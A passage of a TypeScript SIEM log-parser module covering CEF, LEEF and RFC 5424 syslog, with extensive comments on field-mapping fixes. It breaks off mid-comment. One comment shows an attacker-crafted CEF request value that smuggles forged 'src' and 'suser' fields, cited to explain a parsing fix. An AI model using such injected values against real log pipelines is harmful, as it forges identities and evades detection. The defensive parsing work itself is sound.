// AUTO-SPLIT (mechanical) from server/logParsers.ts (pack01-cef).
// Parser bodies are byte-verbatim; only `export` was added. Dispatch ORDER is
// defined solely by server/logParsers.ts — adding a parser here does nothing
// until the barrel's dispatch chain calls it.
import { readJuniperStructuredData, cefListUser, cefIpLiteral, refineCefVendor } from "./vendorForms";
import {
  NormalizedLog, _MONTH_ABBR, _extractIOCsFromMessage, _hashIocs, _iocUrl, _isJsonDoc, _kvZoneSuffix, _parseRfc3164Utc, _suricataObserved, decodeXmlEntities, extractHashIocs, extractIPs,
  azureText, extractTimestamp, normalizeLevel, parseSeverityFromPRI, safeIp, safePort, safeProto, safeUser, unescapeCefValue,
  USER_PROSE_STOPWORDS,
  worstLevel, vendorTime } from "./common";
import { parseAzureADSignIn } from "./pack02-sonicwall";
import { cefDeviceTime, leefDevTime } from "./cefLeefTime";
import { defenderNetworkEnds } from "./defenderNetworkEnds";
import { parseAzureBlobJson, parseAzureNSGFlowJson } from "./pack12-batch-80-json-parsers";
import { parseWindowsCredentialAccess, parseWindowsPowerShellEvent } from "./pack13-juniper-fortinac-varonis-proofpoint-tap-mime";
import { parseAzureFirewallJson, parseGoogleCloudIDSJson } from "./pack14-more-endpoint-email-security";
import { parseAzureAKSAuditJson, parseGCPArtifactRegistryJson, parseGCPBeyondCorpJson } from "./pack15-batch-46-json-parsers-google-workspace-audit";
import { parseCrowdStrikeFalconJson } from "./pack16-batch-33-json-parsers-email-security-pam-ide";
import { _houseCategory } from "./pack18-pingone";
import { canonicalObjectIdentity } from "../lib/objectIdentity";


/**
 * Application-layer protocol names, which CEF's `app=` extension is DEFINED to
 * carry ("Application level protocol, example values are HTTP, HTTPS, SSHv2,
 * Telnet, POP, IMAP, IMAPS") and which vendors also use it against — McAfee
 * Endpoint Security sends `app=chrome.exe`.
 *
 * A pass-list of protocols rather than a guess at what a program looks like: a
 * value IN this set is certainly not an installed program, and everything else
 * is left alone. That direction matters — a new protocol nobody listed here
 * lands in `application` as it does today, which is the behaviour being
 * narrowed, not a new way to be wrong.
 */
const _CEF_APP_PROTOCOLS = new Set([
  "http", "https", "http/2", "h2", "quic", "ftp", "ftps", "sftp", "tftp", "ssh", "sshv2",
  "telnet", "smtp", "smtps", "pop", "pop3", "pop3s", "imap", "imaps", "ldap", "ldaps",
  "dns", "dhcp", "ntp", "snmp", "smb", "smb2", "cifs", "nfs", "rdp", "vnc", "sip", "rtp",
  "mysql", "mssql", "oracle", "postgres", "postgresql", "redis", "mongodb", "kerberos",
  "radius", "tacacs", "icmp", "tcp", "udp", "tls", "ssl", "ipsec", "pptp", "l2tp",
]);
/**
 * The sudo/doas authentication-failure vocabulary, read off the shipped rule
 * library's own sudo-abuse rule rather than invented here.
 */
const _SUDO_FAILURE =
  /\buser NOT in sudoers\b|\bis not allowed to execute\b|\bcommand not allowed\b|\b\d{1,2} incorrect password attempts?\b|pam_unix\(sudo(?:-i)?:auth\)[^\n]{0,70}authentication failure|\ba password is required\b|\bno tty present\b|\bdoas\b[^\n]{0,50}(?:failed|denied|not permitted)/i;

function _cefProgram(v: string | undefined): string | undefined {
  const s = typeof v === "string" ? v.trim() : "";
  if (!s) return undefined;
  return _CEF_APP_PROTOCOLS.has(s.toLowerCase()) ? undefined : s;
}

// ══════════════════════════════════════════════════════════════════════════════
// 1. CEF (Common Event Format)
//    CEF:Version|Device Vendor|Device Product|Device Version|Signature ID|Name|Severity|Extension
// ══════════════════════════════════════════════════════════════════════════════

// The header pattern, compiled once — it was rebuilt for every CEF line.
const _CEF_H = "((?:[^|\\\\]|\\\\.)*)";
const _CEF_HEADER_RE = new RegExp(`CEF:(\\d+)\\|${_CEF_H}\\|${_CEF_H}\\|${_CEF_H}\\|${_CEF_H}\\|${_CEF_H}\\|${_CEF_H}\\|(.*)`);

export function parseCEF(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // Header fields may contain an ESCAPED pipe (`\|`) and backslash (`\\`) per
  // the CEF spec; ArcSight-family emitters put product names and event Names
  // with pipes there. Matching `[^|]*` per field split on the escaped pipe, so
  // every following header field shifted by one and the extension block became
  // `5|src=…` — no sourceIp, severity lost, action wrong.
  const m = line.match(_CEF_HEADER_RE);
  if (!m) return null;
  const unescapeHeader = (s: string) => s.replace(/\\([|\\])/g, "$1");
  for (let hi = 2; hi <= 7; hi++) m[hi] = unescapeHeader(m[hi]);

  const extensions: Record<string, string> = {};
  const extStr = m[8];
  // Parse CEF extension key=value pairs.
  // Strategy: find all "key=" positions, then slice the value between them.
  // CEF extensions are SPACE-DELIMITED key=value pairs, so a new key boundary must be
  // preceded by whitespace (or the start of the extension string) — NOT any `\b\w+=`
  // anywhere. The old `\b(\w+)=` promoted every `word=` substring found INSIDE a value
  // to a top-level field: a WAF/proxy that emits CEF puts the raw request URL into
  // `request=`, so an attacker-chosen query string
  // (`request=http://site/login?u=x&src=10.0.0.1&suser=root act=blocked`) had its
  // `&src=`/`&suser=` promoted to extensions.src/suser and forged sourceIp/user — which
  // feed detection/suppression/SOAR keying (frame a host, evade a brute-force threshold
  // by varying src, spoof user for allowlist match). Requiring a whitespace boundary
  // makes `&src=`/`?u=` inside a value stay part of that value (also stops the real
  // `request` URL being truncated).
  const keyPositions: Array<{ key: string; start: number }> = [];
  const keyRe = /(?:^|\s)(\w+)=/g;
  let km: RegExpExecArray | null;
  while ((km = keyRe.exec(extStr)) !== null) {
    keyPositions.push({ key: km[1], start: km.index + km[0].length });
  }
  for (let ki = 0; ki < keyPositions.length; ki++) {
    const end = ki + 1 < keyPositions.length ? keyPositions[ki + 1].start - keyPositions[ki + 1].key.length - 1 : extStr.length;
    // Values are escaped on the wire exactly as the header is (`\\`, `\=`) —
    // see unescapeCefValue. The header was unescaped here and the extension was
    // not, so a conforming emitter's Windows paths and DOMAIN\user values were
    // stored, displayed and rule-matched with their separators doubled.
    extensions[keyPositions[ki].key] = unescapeCefValue(extStr.slice(keyPositions[ki].start, end).trim());
  }

  // CEF names the file's location in `filePath=` (`filePath` in the spec's
  // extension dictionary; some emitters lower-case it). Only a value that looks
  // like a path is taken — the key is occasionally reused for a URL or a bare
  // file name, and neither is what `fields.filePath` means downstream.
  const cefFilePathRaw = extensions.filePath ?? extensions.filepath;
  const cefFilePath = cefFilePathRaw && /^(?:[A-Za-z]:[\\/]|[\\/]{1,2}|\.{1,2}[\\/])/.test(cefFilePathRaw)
    ? cefFilePathRaw
    : undefined;

  // The rest of CEF's detection surface, which this lane spent on prose.
  //
  // `deviceProcessName` and `fname` were appended to the MESSAGE STRING
  // (`process=excel.exe file=setup.exe`) and set nowhere structured, and
  // `request`, `requestMethod`, `requestClientApplication` and `duser` were not
  // read at all — so of the twelve detection extensions the ArcSight dictionary
  // defines for these fields, ten reached no column a filter, a grouping or a
  // rule can use. Same defect as parseElasticECS one release ago, in the other
  // encoding lane: the substance in a sentence an analyst can read and nothing
  // can match.
  //
  // Each key below is the dictionary's own name for that field, so this is
  // reading a specification rather than guessing spellings. What the corpus
  // actually carries, measured over its 26 CEF lines: fname 5 (all file names),
  // request 3, requestMethod 3, requestClientApplication 1 ("Mozilla/5.0"),
  // deviceProcessName 1 ("excel.exe"), duser 3.
  //
  // REFUSED, with the corpus as the evidence rather than a reading of the spec:
  //   - `externalId` is NOT read as eventId. The dictionary calls it "the ID
  //     used by the originating device", and the three real values are 305122,
  //     123456 and 98 — vendor record ids, not the Windows event codes rules
  //     match on. A record id in EventID is a confident wrong value in a column
  //     with a small known vocabulary.
  //   - `dproc` (destination process) is not read either. There is no column
  //     that means "the process acted upon", and filing it as processName would
  //     name the wrong process on exactly the records that carry both.
  cefListUser(extensions);
  const cefSrcUser = extensions.suser ?? extensions.sourceUserName;
  const cefDstUser = extensions.duser ?? extensions.destinationUserName;
  const cefDetection: Record<string, string | number> = {};
  const cefPut = (k: string, v: string | undefined, cap: number): void => {
    const s = typeof v === "string" ? v.trim() : undefined;
    if (s) cefDetection[k] = s.slice(0, cap);
  };
  // `deviceProcessName` is the dictionary's "process name associated with the
  // event" and `sproc` the source process. Neither is filed as `application`
  // as well: the producing program and the process a rule matches on are two
  // columns, and one value cannot honestly fill both.
  cefPut("processName", extensions.deviceProcessName ?? extensions.sproc, 300);
  cefPut("fileName", extensions.fname ?? extensions.fileName, 128);
  cefPut("requestUrl", extensions.request ?? extensions.requestUrl, 500);
  cefPut("userAgent", extensions.requestClientApplication, 300);
  // `duser` is the TARGET only when the record also names a source user. Three
  // real records settle it: Imperva sends `duser=SVC_REPORTING` with no suser
  // and FortiGate `duser=jdoe` with none — there the destination user is the
  // actor, and it already feeds the `user` column. Forcepoint DLP sends
  // `suser=hthomas@example.com duser=partner@vendor.example`, where duser is
  // the recipient the data went to. Filing duser as the target unconditionally
  // would state the actor twice and leave the first two records with a
  // "target" that is simply themselves.
  if (cefSrcUser) cefPut("targetUser", cefDstUser, 128);
  const cefMethod = extensions.requestMethod?.trim();
  if (cefMethod && /^[A-Za-z]{3,10}$/.test(cefMethod)) cefDetection.httpMethod = cefMethod.toUpperCase();
  // CEF's `shost`/`dhost` are the Source and Destination HOST NAME, and this
  // lane has one hostname column — the asset — so the PEER's name reached
  // storage only as an untyped residual label harvested out of the raw text.
  // `source.domain` and `destination.domain` are first-class ExNorm fields that
  // list `shost`/`dhost` among their own ingest spellings, so the values were
  // being dropped one key-name away from the columns that mean them: of the
  // corpus's CEF lines, four name a destination host (`www.example.com`,
  // `malware.example.com`, `esm.corp.example`, `fileserver01`) and three a
  // source host (`WIN10-ENG-05`, `WKS-RL01`, `host-66`), and all seven columns
  // were empty. A proxy or WAF record whose destination host is
  // `malware.example.com` could not be found by filtering on the destination.
  //
  // The `hostname` chain below is NOT changed. It prefers the source/
  // destination host over the reporting device, which the comment there records
  // as a deliberate choice with its own evidence; this adds the peer columns
  // beside it rather than reordering anything.
  //
  // Shape-guarded, because products do reuse these keys for something else:
  // Meraki sends a MAC address in `dhost` and others send an IP. An address has
  // a typed column of its own and must not be restated in a text one under a
  // different meaning.
  const cefHostName = (v: string | undefined): string | undefined => {
    const s = v?.trim();
    if (!s || s.length > 253) return undefined;
    if (safeIp(s)) return undefined;                                           // an address, not a name
    if (/^[0-9A-Fa-f]{2}(?:[:-][0-9A-Fa-f]{2}){5}$/.test(s)) return undefined;  // a MAC
    if (/^\d+$/.test(s)) return undefined;                                     // an id
    return /^[A-Za-z0-9](?:[A-Za-z0-9._-]*[A-Za-z0-9])?$/.test(s) ? s : undefined;
  };
  cefPut("sourceHostName", cefHostName(extensions.shost ?? extensions.sourceHostName), 253);
  cefPut("destinationHostName", cefHostName(extensions.dhost ?? extensions.destinationHostName), 253);

  // Collect any file hashes that the device emits as named CEF extensions.
  // Different vendors use different keys: fileHash (Palo Alto), oldFileHash,
  // and the common "custom string" cs1Label="SHA256" + cs1=<hash> pattern.
  const cefIocs: string[] = [];
  const pushHashIfHex = (raw: string | undefined, hint?: string) => {
    if (!raw) return;
    const v = raw.trim().toLowerCase();
    if (!/^[a-f0-9]+$/.test(v)) return;
    const tag = hint
      ? hint.toLowerCase()
      : v.length === 64 ? "sha256" : v.length === 40 ? "sha1" : v.length === 32 ? "md5" : undefined;
    if (tag) cefIocs.push(`${tag}:${v}`);
  };
  pushHashIfHex(extensions.fileHash);
  pushHashIfHex(extensions.oldFileHash);
  // cs1Label / cs2Label / ... carry the type for cs1 / cs2 — common for hashes
  for (let i = 1; i <= 6; i++) {
    const label = extensions[`cs${i}Label`];
    const value = extensions[`cs${i}`];
    if (label && value && /hash|md5|sha1|sha256|sha-?256/i.test(label)) pushHashIfHex(value, label);
  }

  // The label/value pairs are how CEF carries anything the standard extension
  // set has no field for — and vendors put the VERDICT there. Cortex XDR sends
  // `cs1Label=action cs1=Blocked cs2Label=category cs2=Malware`; only the hash
  // labels above were being resolved, so the block verdict was discarded and
  // `action` fell through to the CEF Name ("Behavioral Threat detected"), which
  // is an event title, not an outcome. Resolve every labelled pair once, then
  // use it for the verdict and surface the rest in the message.
  const labelled: Record<string, string> = {};
  for (const prefix of ["cs", "cn", "flexString", "flexNumber", "deviceCustomString", "deviceCustomNumber"]) {
    for (let i = 1; i <= 6; i++) {
      const label = extensions[`${prefix}${i}Label`];
      const value = extensions[`${prefix}${i}`];
      if (label && value) {
        const k = label.toLowerCase().trim();
        if (labelled[k] === undefined) labelled[k] = value;
      }
    }
  }
  const labelledVerdict = labelled["action"] ?? labelled["outcome"] ?? labelled["verdict"]
                       ?? labelled["disposition"] ?? labelled["result"];
  // Everything except the hash pairs (already in iocs[]) and the verdict
  // (already in `action`) goes on the message so rules can read it.
  const labelledExtra = Object.entries(labelled)
    .filter(([k]) => !/hash|md5|sha1|sha256|sha-?256|^action$|^outcome$|^verdict$|^disposition$|^result$/i.test(k))
    .map(([k, v]) => `${k}=${v}`)
    .join(" ");
  // Through _iocUrl for the same reason the message sweep is: a WAF that emits
  // CEF puts the request URL in `request=`, and a health probe to a loopback
  // upstream is as much a `request=` as an exploit attempt is.
  { const u = _iocUrl(extensions.request); if (u) cefIocs.push(`url:${u}`); }

  return refineCefVendor(m[2], m[3], m[5], m[6], extensions, {
    timestamp: extensions.rt ? cefDeviceTime(extensions.rt) :   // yearless/zoned: see cefLeefTime.ts
               extensions.end ? cefDeviceTime(extensions.end) : new Date(),
    source: `${m[2]}/${m[3]}`,
    // CEF field 7 is the vendor's severity, and some vendors do not vary it.
    // Forcepoint stamps 0 on EVERY web transaction, permitted and blocked
    // alike, so a blocked download from a Malicious Web Sites category graded
    // `debug` — below `info`, below everything. The record says `act=blocked`
    // right beside it. This is the mirror of the Check Point note above: there
    // the action keyword alone under-alerted and the severity field was the
    // fix; here the severity field alone under-alerts and the action is. Take
    // the worst of the two, exactly as that path does, and never lower a
    // record the vendor graded highly.
    level: /^(?:block|deny|denied|drop|reject|quarantin|terminat|prevent)/i
      .test(String(extensions.act ?? labelledVerdict ?? ""))
      ? worstLevel(normalizeLevel(m[7]), "warn")
      : normalizeLevel(m[7]),
    // CEF field 5 is the Device Event Class ID — the SIGNATURE identifier, which
    // the spec explicitly allows to be "a string or an integer". It was written
    // straight into `category`, so the taxonomy filled with per-event values:
    // `1000552`, `34060`, `1:41978:5`, `agent:031`, `00013`, `400`, `301`,
    // `GNRL_EV_SUSPICIOUS_OBJECT_FOUND`, `EGRESS-USB` — all observed from real
    // CEF records in the corpus. `category` is a FILTER and GROUPING dimension:
    // a value that changes per event gives it unbounded cardinality and can
    // never be written into a rule, because there is nothing stable to write.
    //
    // The class id is genuinely worth keeping — it is CEF's analogue of a Snort
    // SID — so it moves to `fields.signatureId`, and `category` takes the class
    // id only when it happens to name a house bucket ("THREAT" → threat).
    // Otherwise `security`, which is what a CEF record is.
    // Stump Industries, LLC
    category: _houseCategory(m[5]) ?? "security",
    // `filePath` is CEF's own `filePath=` extension, and the reason it is filed
    // HERE rather than left to the post-parse detection sweep is escaping: that
    // sweep reads the RAW line, where the value is still `C:\\Downloads\\…`.
    // The parser is the only place that holds the unescaped form, and parser
    // fields win the merge — so without this the correct value existed for one
    // function call and was then overwritten by the doubled one.
    fields: (m[5] || cefFilePath || Object.keys(cefDetection).length)
      ? { ...cefDetection, ...(m[5] ? { signatureId: m[5] } : {}), ...(cefFilePath ? { filePath: cefFilePath } : {}) }
      : undefined,
    // v13 QA #2: CEF Name (m[6]) is a SHORT label like "Traffic" or "Threat".
    // The actual evidence — "C2 beaconing detected to 1.2.3.4" — lives in
    // the msg= extension. Scoring ran against m[6] alone, so high-severity
    // threats with a generic Name field scored 0 and were dropped. Append
    // msg= to the message so the gate has the real text to score against.
    message: ((extensions.msg
      ? `${m[6] || "cef"}: ${extensions.msg}`
      : (m[6] || line))
      // …and the VERDICT belongs in the text too. `labelledVerdict` reads only
      // the labelled cs<N>Label/cs<N> pairs, so CEF's own standard `act=` key
      // never reached the message: a Forcepoint record whose Name field reads
      // "Transaction permitted" — its generic event label — was stored saying
      // exactly that, while `act=blocked` sat unshown one field over. A message
      // that states the opposite of what happened is worse than a thin one.
      + (labelledVerdict ?? extensions.act ? ` action=${labelledVerdict ?? extensions.act}` : "")
      + (labelledExtra ? ` ${labelledExtra}` : "")
      + (extensions.deviceProcessName ? ` process=${extensions.deviceProcessName}` : "")
      + (extensions.fname ? ` file=${extensions.fname}` : "")).substring(0, 2000),
    // CEF shost/dhost are Source/Destination *Host Name* (hostnames), NOT IPs — they
    // feed `hostname` below. They must NOT sit in the IP chain: they were ordered ahead
    // of sourceAddress/destinationAddress (the long-form IP fields), so a CEF event using
    // shost + sourceAddress wrote the hostname into the IP-typed sourceIp and discarded the
    // real IP, breaking IP correlation / GeoIP / IOC-blocklist matching.
    // …unless the product wrote an ADDRESS there, which CyberArk does on every
    // record (`shost=10.20.4.14`): then it is the only source address the event
    // has, and it is not a host name.
    sourceIp: safeIp(extensions.src || extensions.srcip || extensions.sourceAddress) ?? safeIp(cefIpLiteral(extensions.shost)),
    destinationIp: safeIp(extensions.dst || extensions.dstip || extensions.destinationAddress) ?? safeIp(cefIpLiteral(extensions.dhost)),
    // CEF defines a SHORT and a FULL name for most keys, and products emit
    // either — ArcSight's own SDK writes the full form. The two addresses above
    // already accept `sourceAddress`/`destinationAddress`, which is the intent;
    // every other field accepted only the short name, so a producer using full
    // names lost its port, user, protocol, host and action. `spt`/`sourcePort`
    // is deliberately still absent: the schema carries ONE port and it is the
    // destination.
    port: safePort(extensions.dpt || extensions.dstport || extensions.destinationPort),
    protocol: safeProto(extensions.proto || extensions.transportProtocol),
    // act is the canonical CEF action field ("blocked", "allowed", "alerted").
    // Fall back to the Name field (m[6]) when act is absent — many CEF
    // producers omit act for non-network events and rely on Name to convey
    // the operation. Length-bound so a giant Name doesn't pollute the
    // structured field.
    action: extensions.act ?? extensions.deviceAction ?? labelledVerdict ?? (m[6] && m[6].length <= 64 ? m[6] : undefined),
    user: safeUser(extensions.suser || extensions.sourceUserName
      || extensions.duser || extensions.destinationUserName || extensions.user),
    // dvchost/ahost identify the reporting device/agent — the natural
    // hostname for endpoint (EDR) CEF events where shost/dhost are absent.
    // The full-name siblings are added IN THE SAME POSITIONS. The ordering here
    // prefers the source/destination host over the reporting device, which is a
    // deliberate choice the comment above records for EDR events — the endpoint
    // is the asset, not the console. Reordering it is a separate decision with
    // its own evidence, so accepting the spec's full names must not change it.
    hostname: [extensions.shost, extensions.sourceHostName, extensions.dhost, extensions.destinationHostName,
      extensions.dvchost, extensions.deviceHostName, extensions.ahost, extensions.agentHostName]
      .find((h) => h && !cefIpLiteral(h)),
    // `application` means the producing PROGRAM, and this chain held neither
    // thing it was filled with. The dictionary defines `app` as the
    // "application level protocol" — its own examples are HTTP, HTTPS, SSHv2,
    // Telnet, POP, IMAP — and `requestClientApplication` as the User-Agent. Of
    // the five corpus CEF records that populated this column, four held one of
    // those two: `HTTPS` twice, `http` once and `Mozilla/5.0` once. Grouping by
    // application showed a wire protocol and a browser build string as if they
    // were installed programs, and the one record that did name a program —
    // Cortex XDR's `deviceProcessName=excel.exe` — left the column empty while
    // spending the value on the message.
    //
    // Resolved on the VALUE, because vendors use `app` both ways and the fourth
    // corpus record proves it: McAfee Endpoint Security sends `app=chrome.exe`,
    // which is a program and stays. A value that names an application-layer
    // protocol does not. The User-Agent moves to `fields.userAgent`, which is
    // the column that means it, and `deviceProcessName` goes to
    // `fields.processName` rather than here — see the note above on why one
    // value does not fill two columns.
    application: _cefProgram(extensions.app),
    iocs: cefIocs.length ? cefIocs : undefined,
    rawLine: line,
    parserUsed: "cef",
  });
}

// ══════════════════════════════════════════════════════════════════════════════
// 2. LEEF (Log Event Extended Format — IBM QRadar)
//    LEEF:Version|Vendor|Product|Version|EventID|Extension
// ══════════════════════════════════════════════════════════════════════════════

export function parseLEEF(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // LEEF 1.0: '|' is the extension separator
  // LEEF 2.0: extension separator is configurable, defaults to tab, but
  //          some implementations also use '|' for compatibility with 1.0.
  // Pre-fix the regex matched both versions but always split on tab —
  // a real LEEF 1.0 line with pipe-separated extensions had ZERO
  // extensions parsed, fallback message was 'Vendor EventID' with no
  // signal. Detect the separator: tab if any present in the extension
  // section, else fall back to '|'.
  // LEEF 2.0 adds an explicit delimiter-character field BEFORE extensions:
  //   "LEEF:2.0|Vendor|Product|Version|EventID|<delim>|key=val<delim>key=val..."
  // Try the 6-header form first; fall back to the 5-header LEEF 1.0 form.
  let m = line.match(/LEEF:(2(?:\.\d+)?)\|([^|]*)\|([^|]*)\|([^|]*)\|([^|]*)\|([^|]*)\|(.*)/);
  let extStr: string;
  let sep: string;
  let v = "";
  let vendor = "";
  let product = "";
  let prodVer = "";
  let eventId = "";
  if (m) {
    v = m[1]; vendor = m[2]; product = m[3]; prodVer = m[4]; eventId = m[5];
    // Explicit delimiter field. The LEEF 2.0 spec allows it as a literal character OR
    // as a hex escape (x09 or 0x09 = tab) — producers commonly use the hex form because
    // a literal tab in the header is awkward. Decode the hex form; a raw x09 used verbatim
    // as the split string never matches the actual tab, collapsing every extension into one.
    sep = m[6] && m[6].length > 0 ? m[6] : "\t";
    if (/^0?x[0-9a-fA-F]{2}$/.test(sep)) sep = String.fromCharCode(parseInt(sep.replace(/^0?x/i, ""), 16));
    extStr = m[7];
  } else {
    m = line.match(/LEEF:(\d+(?:\.\d+)?)\|([^|]*)\|([^|]*)\|([^|]*)\|([^|]*)\|(.*)/);
    if (!m) return null;
    v = m[1]; vendor = m[2]; product = m[3]; prodVer = m[4]; eventId = m[5];
    extStr = m[6];
    sep = extStr.includes("\t") ? "\t" : "|";
  }
  const extensions: Record<string, string> = {};
  // Cap at 1000 extensions — real LEEF logs have <100. A malformed line with
  // 100k tab-separated fragments would otherwise allocate a huge array.
  for (const pair of extStr.split(sep).slice(0, 1000)) {
    const eqIdx = pair.indexOf("=");
    if (eqIdx > 0) extensions[pair.substring(0, eqIdx)] = pair.substring(eqIdx + 1);
  }

  // Hash IOCs: LEEF emitters commonly use fileHash, md5, sha1, sha256.
  const leefIocs: string[] = [];
  const addHash = (raw: string | undefined, hint?: string) => {
    if (!raw) return;
    const v = raw.trim().toLowerCase();
    if (!/^[a-f0-9]+$/.test(v)) return;
    const tag = hint?.toLowerCase()
      ?? (v.length === 64 ? "sha256" : v.length === 40 ? "sha1" : v.length === 32 ? "md5" : undefined);
    if (tag) leefIocs.push(`${tag}:${v}`);
  };
  addHash(extensions.fileHash);
  addHash(extensions.sha256, "sha256");
  addHash(extensions.sha1, "sha1");
  addHash(extensions.md5, "md5");
  { const u = _iocUrl(extensions.url); if (u) leefIocs.push(`url:${u}`); }
  if (extensions.cve && /^CVE-/i.test(extensions.cve)) leefIocs.push(`cve:${extensions.cve.toUpperCase()}`);

  // LEEF devTime: epoch millis, or a string read through `devTimeFormat` when the
  // record names one (a Java SimpleDateFormat pattern), else the CEF shapes —
  // yearless and zoned included. See cefLeefTime.ts. Unparseable -> ingest time.
  const leefTs = extensions.devTime ? leefDevTime(extensions.devTime, extensions.devTimeFormat) : new Date();
  return {
    timestamp: isNaN(leefTs.getTime()) ? new Date() : leefTs,
    source: `${vendor}/${product}`,
    // `sev` is LEEF's own numeric attribute, but plenty of vendors send a NAMED
    // `severity=` extension instead — Check Point SmartDefense among them. With
    // only `sev` consulted, a Check Point IPS drop of MS17-010 (EternalBlue)
    // carrying `severity=Critical` was graded `info` and sat below every alert.
    // Stump Industries, LLC
    level: normalizeLevel(extensions.sev || extensions.severity || "info"),
    // The LEEF EventID is the same trap as CEF's Device Event Class ID: it is a
    // per-event identifier, and `Accept`, `Drop`, `41`, `99`, `5` and `Malware`
    // all reached storage as ExSIEM categories from real LEEF records. Its
    // VERDICT meaning already survives — `action` reads it below, and
    // Accept/Drop normalise to allow/block — so nothing is lost by keeping the
    // identifier in `fields` and giving `category` a stable bucket.
    // LEEF's spec has a `cat` attribute that IS the event category, and it was
    // never consulted: `cat=Firewall` sat unread while the EventID took the
    // column. Prefer it, fold both through the house pass-list, and keep the
    // identifier where it belongs.
    category: _houseCategory(extensions.cat) ?? _houseCategory(eventId) ?? "security",
    fields: {
      ...(eventId ? { eventId } : {}),
      ...(extensions.cat ? { vendorCategory: extensions.cat } : {}),
      // Same rule as the CEF lane: the destination user is the TARGET only when
      // the record also names a source user. Without that condition the two
      // records where `dstUserName` is the actor would state it twice, once as
      // the user and once as its own target. No corpus LEEF line carries either
      // attribute, so this is the policy made consistent across the lanes
      // rather than a measured loss — the gate exercises it directly.
      ...(extensions.srcUserName && extensions.dstUserName
        ? { targetUser: extensions.dstUserName.trim().slice(0, 128) } : {}),
    },
    // Surface msg= alongside the EventID label so the scorer sees the
    // threat description (mirrors the CEF Bug #2 fix).
    // …and when there is no `msg=` the fallback was the VENDOR and the EVENT
    // ID: "Trend Micro 4000000". Deep Security, and LEEF generally, names the
    // event in `name=` and describes it in `desc=` — a blocked Apache Struts
    // OGNL injection carried its signature name, its severity and its action as
    // parsed attributes and displayed none of them. Compose from what the
    // record actually named; the vendor/id form remains the last resort.
    message: extensions.msg
      ? `${eventId || "leef"}: ${extensions.msg}`
      : ([extensions.name || "",
          extensions.desc && extensions.desc !== extensions.name ? extensions.desc : "",
          extensions.cat ? `cat=${extensions.cat}` : "",
          extensions.act ? `act=${extensions.act}` : "",
          extensions.sev ? `sev=${extensions.sev}` : "",
          extensions.src && extensions.dst
            ? `${extensions.src} → ${extensions.dst}${extensions.dstPort || extensions.dstport ? ":" + (extensions.dstPort || extensions.dstport) : ""}` : ""]
         .filter(Boolean).join(" ") || `${vendor} ${eventId}`),
    // identSrc is the LEEF "identity source" address — per the IBM QRadar /
    // Juniper JSA LEEF spec it is "an extra IPv4 or IPv6 address" that ties an
    // event to a true user/host identity, NOT a user name. It belongs at the
    // END of the IP chain (a last-resort source IP for identity-only events),
    // never in the `user` chain — see the fix on that field below.
    sourceIp: safeIp(extensions.src || extensions.srcip || extensions.sourceAddress || extensions.identSrc),
    destinationIp: safeIp(extensions.dst || extensions.dstip || extensions.destinationAddress),
    port: safePort(extensions.dstPort || extensions.dstport),
    protocol: safeProto(extensions.proto),
    // LEEF EventID is often the canonical action descriptor ("Accept", "Drop"),
    // so it is promoted when the extensions carry nothing more specific — but a
    // PURELY NUMERIC EventID is an identifier, not a verdict. `action="41"`
    // matches no rule and, being per-event, gives the outcome column unbounded
    // cardinality: the same defect as the category above, one field over. The
    // number is still in fields.eventId. Stump Industries, LLC
    action: extensions.action
      ?? (eventId && eventId.length <= 64 && !/^\d+$/.test(eventId) ? eventId : undefined),
    // `usrName` is the LEEF-standard user-name attribute. `identSrc` used to sit
    // in this chain, but it is an IPv4/IPv6 address (see sourceIp above): a LEEF
    // identity event that carried identSrc without usrName wrote the IP into the
    // username field, poisoning user-keyed UEBA / identity correlation / allowlist
    // matching with an address. usrName (or a bare `user=`) is the only real name here.
    //
    // `srcUserName` and `dstUserName` are LEEF's own attributes for the same
    // thing and were read by NEITHER chain, so a record naming the actor in the
    // spec's source-user attribute had no user at all — while the CEF lane one
    // function over has always read `suser`/`sourceUserName` and
    // `duser`/`destinationUserName` into this column. The same logical field,
    // two encodings, one of them answering. Appended rather than reordered, so
    // a record carrying `usrName` is unaffected, and in the CEF chain's order:
    // the source user, then the destination user.
    user: safeUser(extensions.usrName || extensions.user
      || extensions.srcUserName || extensions.dstUserName),
    // identHostName/hostname are the LEEF-standard endpoint identifiers;
    // Cortex XDR emits the agent host in resource=.
    hostname: extensions.devName || extensions.identHostName || extensions.hostname || extensions.resource,
    application: extensions.proc || extensions.application,
    iocs: leefIocs.length ? leefIocs : undefined,
    rawLine: line,
    parserUsed: "leef",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 3. Syslog RFC 5424
//    <PRI>VERSION TIMESTAMP HOSTNAME APP-NAME PROCID MSGID [SD] MSG
// ══════════════════════════════════════════════════════════════════════════════

export function parseSyslog5424(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // v13 QA #9: structured data slot is `-` (NILVALUE per RFC 5424 §6.3)
  // when no SD is present. The previous regex only matched `[stuff]`, so
  // a NILVALUE log fell through and the literal `-` was prepended to the
  // captured message, breaking downstream parsers that try to match the
  // inner CEF/Zeek/etc. text. Accept both forms — bracketed SD OR `-`.
  //
  // The SD element body must also allow MULTIPLE elements (RFC 5424 §6.5
  // routinely emits `[timeQuality …][origin …]`) and escaped `]` (`\]`, §6.3.3).
  // A single `[^\]]*` element stopped at the first `]`, spilling every later
  // SD element — or the text after an escaped `]` — into the message field,
  // which corrupts full-text detection matches and defeats the inner-payload
  // re-parse (a syslog-wrapped CEF/Zeek line no longer starts cleanly). Match
  // one-or-more `[...]` elements, honoring escapes.
  const m = line.match(/^<(\d{1,3})>(\d)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(?:-|(?:\[(?:[^\]\\]|\\.)*\])+)\s*(.*)/);
  if (!m) return null;

  const { level } = parseSeverityFromPRI(parseInt(m[1]));

  // Defend against attacker-crafted timestamps. `new Date(garbage)` returns an
  // Invalid Date object; `.toISOString()` later throws RangeError and kills
  // the ingestion worker. Fall back to "now" when the parsed date isn't valid.
  const parsedTs = new Date(m[3]);
  const tsValid = !isNaN(parsedTs.getTime());

  // Prefer the appname for source; if it's NILVALUE (`-`) fall back to
  // hostname, and if that's also `-` use a literal "syslog" rather than
  // storing the dash (which downstream gates can't reason about).
  const app  = m[5] !== "-" ? m[5] : undefined;
  const host = m[4] !== "-" ? m[4] : undefined;

  // parseSyslog3164 has an AUTH_PROGRAM_RE hand-off to parseAuthLog (F-006);
  // this parser had none, and the dispatcher's inner re-parse cannot rescue it
  // because the bare body ("Failed password for root from …") carries no syslog
